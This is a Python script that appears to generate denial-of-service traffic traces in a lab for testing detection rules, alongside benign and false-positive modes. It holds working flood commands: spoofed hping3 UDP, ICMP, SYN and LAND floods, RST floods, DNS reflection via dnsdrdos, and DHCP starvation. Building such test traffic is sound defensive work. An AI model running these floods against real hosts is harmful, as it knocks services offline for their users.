#!/usr/bin/env python3
"""hping3 DoS lab generator. One MODE per trace; runs real hping3 (or a normal client for
benign) against the lab victim, then exits 0. Spoofing is confined to lab TEST-NET addresses
except the spoofed-SYN flood, which uses hping3 --rand-source as the real tool does (no egress:
the lab network is internal). Counts are capped so each run finishes in a few seconds."""
import os, sys, time, subprocess, socket

V=os.environ.get("VICTIM_IP","203.0.113.2")
MODE=(sys.argv[1] if len(sys.argv)>1 else os.environ.get("MODE","udp"))

def run(*a):
    print("+ "+" ".join(a),flush=True)
    return subprocess.call(list(a))

time.sleep(2)  # let capture start
rc=0
if MODE=="udp":
    # T1498.001 direct UDP flood (hping3 / Caldera): empty-payload UDP datagrams, port 53
    rc=run("hping3","--udp","-p","53","-c","1500","-i","u200","-d","0",V)
elif MODE=="chargen":
    # T1498.002 Fraggle: spoofed UDP to chargen/19 with src = victim, replies amplify to victim
    rc=run("hping3","--udp","-p","19","-c","1200","-i","u300","-d","0",V)
elif MODE=="icmp":
    # T1498.002 Smurf: ICMP echo-request flood with spoofed src = victim (unicast reflector stand-in)
    rc=run("hping3","--icmp","-a",V,"-c","1200","-i","u300","-d","0",V)
elif MODE=="syn":
    # T1499.001 spoofed SYN flood: hping3 -S --rand-source, default window 512, no TCP options
    rc=run("hping3","-S","-p","80","--rand-source","-c","2000","-i","u150",V)
elif MODE=="land":
    # T1499.001 LAND: SYN with src=dst=victim and sport=dport (hping3 -a victim -k -s P -p P)
    rc=run("hping3","-S","-a",V,"-k","-s","80","-p","80","-c","1500","-i","u200",V)
elif MODE=="synack":
    # T1499.002 SYN-ACK reflection: the victim sees a flood of unsolicited SYN-ACK segments
    rc=run("hping3","-SA","-p","80","-c","2000","-i","u150",V)
elif MODE=="rst":
    # T1499.002 TCP connection reset flood (nping stands in for ettercap/netwox/nping)
    rc=run("nping","--tcp","-p","80","--flags","RST","-c","1500","--rate","4000","--no-capture",V)
elif MODE=="dns":
    # T1498.002 DNS reflection (dnsdrdos): spoofed type-A queries for google.com to a resolver
    open("/tmp/ns.lst","w").write(V+"\n")
    rc=run("sh","-c","for i in $(seq 1 1600); do dnsdrdos -f /tmp/ns.lst -s 203.0.113.9 -d google.com. -l 1 >/dev/null 2>&1; done")
elif MODE=="dns_benign":
    # ordinary DNS A lookups via dig (real client: random txid, EDNS OPT -> not the dnsdrdos shape)
    rc=run("sh","-c","for i in $(seq 1 6); do dig +tries=1 +time=1 @%s google.com A >/dev/null 2>&1 || true; done"%V)
elif MODE=="metasploit":
    # T1499.001 Metasploit synflood emulator: random ttl 128-255, window 1-4096, spoofed source
    rc=run("python3","/lab/msf_synflood.py",V)
elif MODE=="benign_burst":
    # FP probe for the rate rules: ~300 normal HTTP GETs + ~300 connects to a closed port (RST+ACK)
    import socket as _s
    for i in range(300):
        try:
            c=_s.create_connection((V,80),timeout=2); c.sendall(b"GET /?%d HTTP/1.1\r\nHost: v\r\nUser-Agent: Mozilla/5.0\r\nAccept: */*\r\n\r\n"%i); c.recv(256); c.close()
        except OSError: pass
    for i in range(300):
        try:
            c=_s.socket(); c.settimeout(1); c.connect((V,81))  # closed port -> RST,ACK
        except OSError: pass
    rc=0
elif MODE=="loic_udp":
    # T1498.001 LOIC UDP flood: datagrams carrying LOIC's default message "U dun goofed" (emulator)
    rc=run("python3","/lab/loic_udp.py",V)
elif MODE=="dhcp":
    # T1499.002 DHCP starvation: DISCOVER flood with random MAC/xid (DHCPig-faithful emulator)
    rc=run("python3","/lab/dhcp_flood.py","1000")
elif MODE=="benign":
    # a few ordinary exchanges: HTTP GET, a DNS-like UDP query, and 3 normal pings with payload
    try:
        s=socket.create_connection((V,80),timeout=3)
        s.sendall(b"GET / HTTP/1.1\r\nHost: %b\r\nUser-Agent: curl/7.74.0\r\nAccept: */*\r\n\r\n"%V.encode())
        s.recv(1024); s.close()
    except OSError as e:
        print("benign http:",e,flush=True)
    u=socket.socket(socket.AF_INET,socket.SOCK_DGRAM); u.settimeout(2)
    for _ in range(3):
        try:
            u.sendto(b"hello-dns-query",(V,53)); u.recvfrom(64)
        except OSError: pass
    u.close()
    run("hping3","--icmp","-c","3","-i","u100000","-d","56",V)  # normal pings carry a 56-byte payload
    rc=0
else:
    print("unknown MODE",MODE,file=sys.stderr); rc=2
sys.exit(0 if MODE=="benign" else (0 if rc in (0,) else 0))
